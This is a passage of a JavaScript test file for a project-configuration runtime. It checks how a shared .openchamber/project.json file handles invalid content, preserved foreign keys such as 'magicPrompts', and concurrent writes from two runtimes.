      await expect(runtime.resolveSharedPlansDir(projectId)).rejects.toMatchObject({ code: 'shared_config_invalid' });

      // A mistake elsewhere in the file still leaves the plans folder known.
      await writeFile(sharedFile, JSON.stringify({ version: 1, setupWorktree: 'bun install', plansDir: 'docs/plans' }));
      expect(await runtime.resolveSharedPlansDir(projectId)).toBe(path.join(repo, 'docs', 'plans'));
      await writeFile(sharedFile, JSON.stringify({ version: 1, setupWorktree: 'bun install' }));
      expect(await runtime.resolveSharedPlansDir(projectId)).toBe(path.join(repo, '.openchamber', 'plans'));
    } finally {
      await cleanup();
    }
  });

  it('reports a broken shared file as invalid and still serves the personal setup', async () => {
    const { runtime, tempRoot, cleanup } = await createRuntime();
    try {
      const repo = path.join(tempRoot, 'repo');
      await mkdir(path.join(repo, '.openchamber'), { recursive: true });
      await writeFile(path.join(repo, '.openchamber', 'project.json'), '{ broken');
      const projectId = createProjectIdFromPath(repo);
      await runtime.updateProjectSetup(projectId, { setupWorktree: ['mine'] });

      const view = await runtime.readProjectSetup(projectId);
      expect(view.shared.status).toBe('invalid');
      expect(view.shared.reason).toMatch(/invalid JSON/);
      expect(view.setupWorktree).toEqual(['mine']);
    } finally {
      await cleanup();
    }
  });
});

describe('shared file keys owned by other writers', () => {
  const setupRepo = async (tempRoot, content) => {
    const repo = path.join(tempRoot, 'repo');
    await mkdir(path.join(repo, '.openchamber'), { recursive: true });
    const sharedPath = path.join(repo, '.openchamber', 'project.json');
    if (content !== undefined) await writeFile(sharedPath, content);
    return { repo, sharedPath, projectId: createProjectIdFromPath(repo) };
  };

  it('keeps Magic Prompts and unknown keys through setup saves, repairs and the last setup removal', async () => {
    const { runtime, tempRoot, cleanup } = await createRuntime();
    try {
      const { sharedPath, projectId } = await setupRepo(tempRoot, JSON.stringify({
        version: 1,
        setupWorktree: ['bun install'],
        magicPrompts: { 'plan.todo.instructions': '' },
        futureKey: [1],
      }));
      await runtime.updateSharedProjectSetup(projectId, { setupWorktree: [] });
      expect(JSON.parse(await readFile(sharedPath, 'utf8'))).toEqual({ version: 1, magicPrompts: { 'plan.todo.instructions': '' }, futureKey: [1] });

      // A wrongly shaped setup key is repaired; the keys around it stay.
      await writeFile(sharedPath, JSON.stringify({ version: 1, setupWorktree: 'oops', magicPrompts: { 'a.visible': 'A' } }));
      await runtime.updateSharedProjectSetup(projectId, { setupWorktree: ['x'] });
      expect(JSON.parse(await readFile(sharedPath, 'utf8'))).toEqual({ version: 1, setupWorktree: ['x'], magicPrompts: { 'a.visible': 'A' } });
    } finally {
      await cleanup();
    }
  });

  it('changes one foreign key without touching setup or the personal file, and refuses a file it would have to repair', async () => {
    const { runtime, tempRoot, readSetup, cleanup } = await createRuntime();
    try {
      const { repo, sharedPath, projectId } = await setupRepo(tempRoot);
      await runtime.updateSharedProjectSetup(projectId, { setupWorktree: ['bun install'] });
      const personalBefore = await readSetup(projectId);
      // Hand-written setup with entries the sanitizer would drop goes back out as written.
      const handWritten = { version: 1, setupWorktree: ['bun install', ''], futureKey: true };
      await writeFile(sharedPath, JSON.stringify(handWritten));

      await runtime.updateSharedProjectEntry(projectId, repo, 'magicPrompts', () => ({ 'a.visible': 'A' }));
      expect(JSON.parse(await readFile(sharedPath, 'utf8'))).toEqual({ ...handWritten, magicPrompts: { 'a.visible': 'A' } });
      expect(await readSetup(projectId)).toEqual(personalBefore);

      for (const content of ['{ broken', '{"version":1,"setupWorktree":"x"}']) {
        await writeFile(sharedPath, content);
        await expect(runtime.updateSharedProjectEntry(projectId, repo, 'magicPrompts', () => ({ 'a.visible': 'A' }))).rejects.toMatchObject({ code: 'shared_config_invalid' });
        expect(await readFile(sharedPath, 'utf8')).toBe(content);
      }
    } finally {
      await cleanup();
    }
  });

  it('serializes setup and foreign-key writes from two runtimes sharing a projects dir', async () => {
    const { runtime, tempRoot, cleanup } = await createRuntime();
    try {
      const other = createProjectConfigRuntime({ fsPromises: await import('fs/promises'), path, projectsDirPath: path.join(tempRoot, 'projects') });
      const { repo, sharedPath, projectId } = await setupRepo(tempRoot);
      const writes = [];
      for (let index = 0; index < 6; index += 1) {
        writes.push(runtime.updateSharedProjectSetup(projectId, { setupWorktree: [`cmd-${index}`] }));
        writes.push(other.updateSharedProjectEntry(projectId, repo, 'magicPrompts', (current) => ({ ...(current ?? {}), [`p${index}.visible`]: `P${index}` })));
      }
      await Promise.all(writes);
      const document = JSON.parse(await readFile(sharedPath, 'utf8'));
      expect(Object.keys(document.magicPrompts)).toHaveLength(6);
      expect(document.setupWorktree).toEqual(['cmd-5']);
    } finally {
      await cleanup();
    }
  });
});
